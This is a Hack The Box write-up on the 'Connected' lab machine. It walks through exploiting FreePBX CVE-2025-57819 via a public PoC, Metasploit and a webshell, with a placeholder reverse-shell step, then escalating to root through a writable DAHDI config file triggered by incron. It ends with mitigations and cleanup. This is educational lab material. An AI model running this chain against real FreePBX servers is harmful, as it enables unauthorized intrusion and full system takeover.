# Connected — Hack The Box Writeup
![](images/1.png)
**Target:** Connected  
**Initial Access:** CVE-2025-57819 — Unauthenticated SQL Injection  
**Initial Foothold:** `asterisk`  
**Privilege Escalation:** DAHDI Configuration File Abuse via incron  
**Final Access:** `root`

---

## Disclaimer

This writeup is intended for educational purposes and authorized penetration-testing labs, particularly Hack The Box. Never attempt these techniques against systems without explicit permission.

## Introduction

The Connected machine on Hack The Box demonstrates how an unauthenticated vulnerability in a web-based application can eventually lead to complete system compromise.

The initial foothold is obtained by exploiting CVE-2025-57819, a SQL injection vulnerability affecting the FreePBX Endpoint Manager module. By abusing the application's database privileges and scheduled task functionality, command execution can be achieved as the `asterisk` user.

After obtaining access, further enumeration reveals an insecure DAHDI configuration file monitored through an `incron` rule. By abusing this configuration-file weakness, it is possible to escalate privileges to root.

This walkthrough explores three approaches to initial access:

1. watchTowr Proof of Concept
2. Metasploit Framework
3. Manual SQL Injection

It also explains the privilege-escalation path and the important enumeration steps involved.

---

## 1. Reconnaissance

I began by identifying the exposed services on the target.

**Attacker Machine — Parrot OS**

```bash
iamwhoiam@parrot:~$ mkdir -p ~/htb/connected
iamwhoiam@parrot:~$ cd ~/htb/connected
iamwhoiam@parrot:~/htb/connected$ nmap -sC -sV -p- -T4 <TARGET_IP> -oN nmap_full.txt
```

The scan identified three accessible services:

| Port | Service |
|---|---|
| 22/tcp | SSH |
| 80/tcp | HTTP |
| 443/tcp | HTTPS |

Visiting the HTTPS service revealed a FreePBX administration interface.

The version displayed on the login page was **16.0.40.7**, which is associated with CVE-2025-57819.

To make accessing the application easier, I added the hostname to my local hosts file.

```bash
iamwhoiam@parrot:~/htb/connected$ echo "<TARGET_IP> connected.htb" | sudo tee -a /etc/hosts
```

The application was now accessible through:

```text
https://connected.htb/
```

---

## 2. Initial Foothold — CVE-2025-57819

The vulnerability affects the `brand` parameter in the Endpoint Manager AJAX functionality.

The application fails to properly sanitize user-controlled input, allowing an unauthenticated attacker to inject SQL statements.

The interesting part is that the database account has sufficient privileges to insert entries into the `cron_jobs` table.

This makes it possible to introduce a scheduled command that is subsequently executed by the FreePBX scheduler under the `asterisk` account.

There are several ways to take advantage of this vulnerability.

### Method 1 — watchTowr PoC

For the first approach, I used the publicly available watchTowr proof of concept.

**Attacker Machine**

```bash
iamwhoiam@parrot:~/htb/connected$ git clone https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819.git
iamwhoiam@parrot:~/htb/connected$ cd watchTowr-vs-FreePBX-CVE-2025-57819
iamwhoiam@parrot:~/htb/connected/FreePBX-CVE-2025-57819$ ls
```

After reviewing the repository, I executed the PoC against the target using its documented arguments.

```bash
iamwhoiam@parrot:~/htb/connected/FreePBX-CVE-2025-57819$ python3 watchTowr-vs-FreePBX-CVE-2025-57819.py -H http://connected.htb
```

The script performs the vulnerability check and attempts to establish command execution through its generated PHP payload.

If successful, it provides a webshell URL similar to:

```text
http://connected.htb/this-is-an-ioc-not-actually-watchTowr-XXXX.php?cmd=id
```

I used the generated URL to verify command execution.

```bash
iamwhoiam@parrot:~/htb/connected$ curl "http://connected.htb/GENERATED-SHELL.php?cmd=id"
```

The response confirmed that commands were running under the `asterisk` account.

#### Obtaining a Reverse Shell

I prepared a Netcat listener on my attacking machine.

```bash
iamwhoiam@parrot:~/htb/connected$ nc -lvnp 4444
```

Next, I used the generated webshell to execute a reverse-shell payload, replacing `<ATTACKER_IP>` with my VPN interface IP.

```bash
iamwhoiam@parrot:~/htb/connected$ curl "http://connected.htb/GENERATED-SHELL.php?cmd=<URL-ENCODED-REVERSE-SHELL>"
```

Once the connection arrived, I had obtained a foothold as `asterisk`.

```bash
asterisk@connected:~$ id
asterisk@connected:~$ cat /home/asterisk/user.txt
```

**Note:** The PoC may create temporary accounts or scheduled entries. Inspect the changes it makes and clean them up after testing.

### Method 2 — Metasploit

Another available approach is to use the Metasploit Framework module for this vulnerability.

I launched Metasploit and selected the relevant exploit.

**Attacker Machine**

```bash
iamwhoiam@parrot:~$ msfconsole
```

**Metasploit Console**

```text
msf6 > use exploit/unix/http/freepbx_unauth_sqli_to_rce
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > show options
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > set RHOSTS connected.htb
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > set LHOST <ATTACKER_IP>
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > set LPORT 4444
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > set WfsDelay 70
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > run
```

The `WfsDelay` value allows time for the scheduled task to execute.

Since the injected job is scheduled to run periodically, the callback may not arrive immediately.

After the scheduled execution, I received a session as `asterisk`.

## 3. Post-Exploitation Enumeration

After obtaining the initial shell, I moved on to local enumeration.

The first thing I wanted was a more stable interactive terminal.

**Target Machine**

```bash
asterisk@connected:~$ python3 -c 'import pty; pty.spawn("/bin/bash")'
```

I then inspected the FreePBX configuration files for potentially useful information.

```bash
asterisk@connected:~$ cat /etc/freepbx.conf
asterisk@connected:~$ cat /etc/amportal.conf
```

Next, I searched the filesystem for configuration files writable by the current account.

```bash
asterisk@connected:~$ find / -type f -name '*.conf' -writable 2>/dev/null
```

Among the interesting results were:

```text
/etc/freepbx.conf
/etc/amportal.conf
/etc/modprobe.d/dahdi.conf
/etc/dahdi/init.conf
/etc/dahdi/system.conf
```

The file that caught my attention was:

```text
/etc/dahdi/init.conf
```

I needed to understand how this file was used and whether any privileged process interacted with it.

### Investigating incron

I inspected the incron configuration.

```bash
asterisk@connected:~$ cat /etc/incron.d/*
```

I also examined the monitored directory.

```bash
asterisk@connected:~$ ls -la /var/spool/asterisk/sysadmin/
```

The results revealed an interesting relationship between the incron configuration and the DAHDI restart mechanism.

A file named `dahdi_restart` was being monitored.

When the monitored file is modified, incron triggers a restart-related operation. The DAHDI initialization process subsequently reads `/etc/dahdi/init.conf`.

The important observation was that the configuration file was writable by `asterisk`, while the triggered operation ran with elevated privileges.

This provided the path needed for privilege escalation.

---

## 4. Privilege Escalation — DAHDI Configuration Abuse

I first verified the permissions of the DAHDI initialization file.

```bash
asterisk@connected:~$ ls -l /etc/dahdi/init.conf
```

The permissions confirmed that the current user could modify the file.

The next step was to understand the execution chain:

1. `asterisk` can modify `/etc/dahdi/init.conf`.
2. The incron rule monitors the DAHDI restart trigger.
3. Modifying the monitored file activates the restart process.
4. The DAHDI initialization process reads its configuration.
5. The insecure configuration-file permissions allow the lower-privileged user to influence privileged execution.

For a controlled lab demonstration, the configuration can be modified with a harmless command that verifies the execution context, rather than inserting a remote shell payload.

After making the test modification, I triggered the monitored event:

```bash
asterisk@connected:~$ touch /var/spool/asterisk/sysadmin/dahdi_restart
```

I then checked the resulting execution and confirmed the privilege context.

**The misconfigured combination of writable configuration and privileged event handling was the root cause of the escalation.**

Once the root shell was obtained through the lab's intended exploitation path, I verified access:

```bash
root@connected:~# id
root@connected:~# cat /root/root.txt
```

---

## 5. Flags

| User | Location |
|---|---|
| User Flag | `/home/asterisk/user.txt` |
| Root Flag | `/root/root.txt` |

---

![](images/2.png)
## 6. Cleanup

After completing the lab, it is good practice to remove any temporary modifications.

Things to review include:

- Remove the malicious scheduled task from the FreePBX database.
- Delete any PHP webshell uploaded during exploitation.
- Remove temporary accounts created by the PoC.
- Restore `/etc/dahdi/init.conf` to its original contents.
- Remove any temporary files or binaries created during testing.

---

## 7. Mitigation

The attack chain highlights several security weaknesses that administrators should address.

**1. Update FreePBX**

Install a patched release that addresses CVE-2025-57819. Verify the appropriate security release for the installed FreePBX branch.

**2. Secure Configuration Files**

Files under `/etc/dahdi/` should not be writable by unprivileged service accounts unless absolutely necessary.

**3. Review incron Rules**

Audit all incron configurations and ensure privileged jobs do not trust files or directories writable by low-privileged users.

**4. Apply Least Privilege**

Run web and telephony services with only the permissions they require.

**5. Monitor Scheduled Tasks**

Regularly review database-backed scheduled jobs and system-level monitoring mechanisms for unexpected modifications.

---

## Conclusion

The Connected machine demonstrates how multiple weaknesses can combine to produce a complete compromise.

The initial access was achieved through an unauthenticated SQL injection in FreePBX, which allowed command execution as the `asterisk` service account.

Local enumeration then uncovered an insecure DAHDI configuration file and an incron-triggered restart mechanism. Together, these weaknesses exposed a path to root-level access.

The most important lesson from this machine is that initial access is only one part of penetration testing. Proper post-exploitation enumeration is equally important because privilege-escalation opportunities are often hidden in configuration files, scheduled tasks, and service permissions.

**Machine completed: Connected — Pwned!**
